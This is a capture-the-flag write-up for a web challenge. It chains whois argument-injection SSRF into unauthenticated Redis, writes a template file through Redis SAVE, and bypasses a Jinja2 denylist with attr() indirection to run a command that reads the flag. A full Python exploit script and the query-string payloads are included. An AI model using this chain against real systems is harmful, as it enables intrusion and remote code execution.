# Who is Whois？ — 夜有夢 (500 pts)

**Flag:** `NHNC{wH0is_t0_R3d1s_s5Rf_Tq9x_Z7mP_97a927514e434dca8c2511df79e92bba}`

## Challenge

> Who is Whois？
> http://chal2.teagod.tech:8003/
> This is not a part of challenge don't break it

A per-team **instancer** challenge — visiting `http://chal2.teagod.tech:8003/` spawns a fresh, isolated
container instance (e.g. `http://<uuid>.chal2.teagod.tech:8003`) via a "create instance" button on the
landing page. No handout files were provided; the entire surface is the live web app.

The app exposes (discovered by recon):
- `/api/whois` (POST, form field `domain`) — runs the system `whois` client against the given domain and
  returns its output.
- `/render?tpl=<name>` — renders a server-side Jinja2 template named `<name>.tpl` from a template directory.
- A root-owned `/flag` file is the objective (confirmed by `/render?tpl=about`, which describes the goal as
  reading root's `/flag`).

## Recon

Since there was no handout, recon was entirely against the live instance:
- `/` and static routes (`/about`, `/robots.txt`, `/sitemap.xml`, etc.) were fetched to map the app.
- `/api/whois` was fuzzed with a range of `domain` payloads. Critically, a naive "input jail" was found: it
  rejects obviously dangerous shell metacharacters (`;`, `|`, `&`, backticks, `$()`) but **allows spaces**.
  That single gap is the whole bug — the app assumes it's blocking shell injection, but it's actually
  building an argument list for the `whois` CLI binary, and `whois` itself accepts `-h HOST -p PORT` flags
  to redirect its query to an arbitrary host/port instead of the real WHOIS network.
- Probing `-h 127.0.0.1 -p 6379 PING` against the `domain` field returned `+PONG` in the whois response body
  — confirming a **Redis server listening on localhost:6379**, reachable only from the app container itself
  (classic SSRF pivot via a client library's own connect-flags, not a browser-facing HTTP SSRF).
- Redis was then fingerprinted (`INFO`, `CONFIG GET dir`, `CONFIG GET dbfilename`) — Redis 6.2.22, unauthenticated,
  with `dir` and `dbfilename` writable via `CONFIG SET`, and no `protected-mode`/auth barrier from localhost.
- `/render?tpl=X` was found to load `/app/tpl/X.tpl` and pass it through Jinja2's `render_template_string`-style
  evaluation. A second "jail" was found here too: the rendered template source is checked for the literal
  substrings `_`, `globals`, `popen`, `read`, and `flag` — any hit is rejected before rendering.

## Vulnerability / key insight

This challenge chains **three separate, individually-survivable weaknesses** into full RCE. The general
lesson in each:

1. **CLI argument-injection SSRF.** Any time user input is concatenated into an argv list for a
   shell/CLI tool (here: `whois <input>` — literally the untrusted string becomes tokens on the whois
   command line), a "blocklist of shell metacharacters" is the wrong mental model. The `whois` client itself
   understands `-h <host> -p <port>` to redirect its query — so **the tool's own legitimate flags become the
   injection primitive**, no shell metacharacter needed at all. This is the WHOIS/`argv`-injection SSRF class:
   any CLI with a "connect elsewhere" flag (`curl -x`, `ping -c`, `whois -h`, `git clone <url>`, `ffmpeg -i`) is
   a pivot if its input isn't strictly validated as a bare hostname/domain.

2. **Unauthenticated Redis as a write-what-where primitive.** Once SSRF reaches Redis, the classic
   `CONFIG SET dir <writable-webroot>` + `CONFIG SET dbfilename <name>.ext` + `SET key <payload>` + `SAVE`
   sequence turns Redis's own RDB persistence into an arbitrary-file-write primitive: Redis dumps the value
   of `key` (plus RDB framing bytes) to `<dir>/<dbfilename>`. If that directory is later read by the app
   (here, the Jinja template loader), the attacker fully controls the "file" content that gets executed/rendered.
   This is a well-known Redis SSRF-to-RCE technique (the RDB-based version of the "Redis to webshell" attack),
   and it works here even though the payload file has RDB header/footer noise around it — Jinja's parser
   only cares about the `{{ ... }}` block, so the binary junk is simply inert template text.

3. **Denylist SSTI filters are bypassed by indirection.** The `/render` jail blocks the *literal strings*
   `_`, `globals`, `popen`, `read`, `flag` appearing in the template source. But Jinja's `attr()` filter and
   `|attr(name)` syntax take the **attribute name as a runtime value**, not as template source text — so the
   forbidden strings never need to appear in the `.tpl` file at all. Instead, the template pulls each
   dangerous identifier out of `request.args` (fully attacker-controlled per-request, and never scanned by
   the source-level jail) at render time:

   ```
   {{ request|attr(request.args.a)|attr(request.args.b)|attr(request.args.c)|attr(request.args.d)(request.args.e)|attr(request.args.d)(request.args.i)(request.args.j)|attr(request.args.f)(request.args.g)|attr(request.args.h)() }}
   ```

   with `?a=__class__&b=__init__&c=__globals__&d=__getitem__&e=__builtins__&i=__import__&j=os&f=popen&g=/flag&h=read`
   walks `request.__class__.__init__.__globals__['__builtins__']['__import__']('os').popen('/flag').read()`
   entirely through query-string values, never through the template text. This is the general technique for
   beating any source-scanning/denylist Jinja jail: if the sandbox only inspects the *template string*, move
   every forbidden token into *data* (request args, cookies, headers, a prior Redis-written value) and pull
   it in via `attr()`/`|attr`/`[]` indirection. The jail's mental model ("scan the source for bad words") is
   broken the moment attribute names can come from anywhere other than the source.

## Exploitation

Full chain, all driven through `/api/whois` (as the Redis command channel) and `/render` (as the trigger):

1. **Create a per-team instance** from the landing page; all requests target that instance's own subdomain
   (`http://<uuid>.chal2.teagod.tech:8003`), overridable via a `CHAL_BASE` env var since it's ephemeral.
2. **Confirm the SSRF pivot:**
   `POST /api/whois  domain=-h 127.0.0.1 -p 6379 PING` → whois client connects to Redis, gets `+PONG`,
   which comes back verbatim in the whois-lookup HTML.
3. **Write the malicious template via Redis**, all through the same `domain=-h 127.0.0.1 -p 6379 <CMD>` channel:
   - `FLUSHDB` (clean slate, avoids clobbering real app data mid-probe)
   - `CONFIG SET dir /app/tpl`
   - `CONFIG SET dbfilename rceattr.tpl`
   - `SET rceattr <jinja-attr-indirection payload, see above>`
   - `SAVE` → Redis writes `/app/tpl/rceattr.tpl` containing the payload string.
4. **Trigger + exfiltrate:**
   `GET /render?tpl=rceattr&a=__class__&b=__init__&c=__globals__&d=__getitem__&e=__builtins__&f=popen&g=/flag&h=read&i=__import__&j=os`
   → Jinja renders the template, walking `request.__class__.__init__.__globals__["__builtins__"]["__import__"]("os").popen("/flag").read()`,
   and the flag comes back inline in the rendered HTML response.

Curated, minimal reproducing script (`solve_request_attr.py` from `solve/attempt-codex-01/`, unchanged apart
from being the exact script that captured the flag):

```python
#!/usr/bin/env python3
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path

BASE = os.environ.get("CHAL_BASE", "http://e8fe605d01e94475a3eb418ecd20d9420.chal2.teagod.tech:8003").rstrip("/")
OUT = Path(__file__).resolve().parent / "solve_request_attr"
OUT.mkdir(exist_ok=True)

NAME = "rceattr"
PAYLOAD = "n{{request.args.n}}x{{request|attr(request.args.a)|attr(request.args.b)|attr(request.args.c)|attr(request.args.d)(request.args.e)|attr(request.args.d)(request.args.i)(request.args.j)|attr(request.args.f)(request.args.g)|attr(request.args.h)()}}"
PARAMS = {
    "a": "__class__",
    "b": "__init__",
    "c": "__globals__",
    "d": "__getitem__",
    "e": "__builtins__",
    "f": "popen",
    "g": "/flag",
    "h": "read",
    "i": "__import__",
    "j": "os",
    "n": os.environ.get("VERIFY_NONCE", "codexnonce"),
}

assert "_" not in PAYLOAD and "/flag" not in PAYLOAD and "globals" not in PAYLOAD and "popen" not in PAYLOAD

def api(domain):
    req = urllib.request.Request(
        BASE + "/api/whois",
        data=urllib.parse.urlencode({"domain": domain}).encode(),
        headers={"Content-Type": "application/x-www-form-urlencoded", "User-Agent": "codex-solve-request-attr"},
        method="POST",
    )
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            return r.status, r.read().decode(errors="replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="replace")
    except Exception as e:
        return "EXC", repr(e)

def redis(cmd):
    return api(f"-h 127.0.0.1 -p 6379 {cmd}")

def render():
    q = {"tpl": NAME}
    q.update(PARAMS)
    url = BASE + "/render?" + urllib.parse.urlencode(q)
    try:
        with urllib.request.urlopen(url, timeout=12) as r:
            return r.status, r.read().decode(errors="replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="replace")
    except Exception as e:
        return "EXC", repr(e)

log = []
for cmd in [
    "FLUSHDB",
    "CONFIG SET dir /app/tpl",
    f"CONFIG SET dbfilename {NAME}.tpl",
    f"SET {NAME} {PAYLOAD}",
    "SAVE",
]:
    st, out = redis(cmd)
    log.append(f"{cmd} => {st} {out[:500]}")
    if st != 200:
        (OUT / "run.log").write_text("\n".join(log), errors="replace")
        print("\n".join(log))
        sys.exit(1)

st, body = render()
log.append(f"render => {st}\n{body[:4000]}")
(OUT / "run.log").write_text("\n".join(log), errors="replace")
(OUT / "render.body").write_text(body, errors="replace")
print("\n".join(log))

m = re.search(r"NHNC\{[^}\s]+\}", body)
if m:
    print("FLAG", m.group(0))
    sys.exit(0)
sys.exit(1)
```

Run it with `CHAL_BASE=http://<your-instance-uuid>.chal2.teagod.tech:8003 python3 solve_request_attr.py`
against a freshly-launched instance (the instance URL is per-team and ephemeral — a hardcoded old instance
in the script will 404/502 once it's torn down; the script defaults to the instance used at solve-time and
must be pointed at a live one via `CHAL_BASE` to reproduce).

## Flag + lesson

`NHNC{wH0is_t0_R3d1s_s5Rf_Tq9x_Z7mP_97a927514e434dca8c2511df79e92bba}`

It worked because each of the app's three defenses only modeled *part* of the attack surface it was
defending: the whois-input filter blocked shell metacharacters but not the CLI's own `-h`/`-p` flags; Redis
was reachable with zero auth once SSRF got a foot in the door, and its own persistence feature (`SAVE`) is a
generic write-what-where primitive against any writable directory; and the Jinja jail scanned only the
*template source string* for bad words, missing that Jinja's `attr()` accepts attribute names as **runtime
data**. The reusable lesson: a denylist that filters *one representation* of the input (shell string,
template text) while a *different* representation (CLI flags, request-arg data flowing into the same
sandboxed evaluator) is left unchecked is not a jail at all — always ask "what channel/indirection did the
filter forget to inspect?"
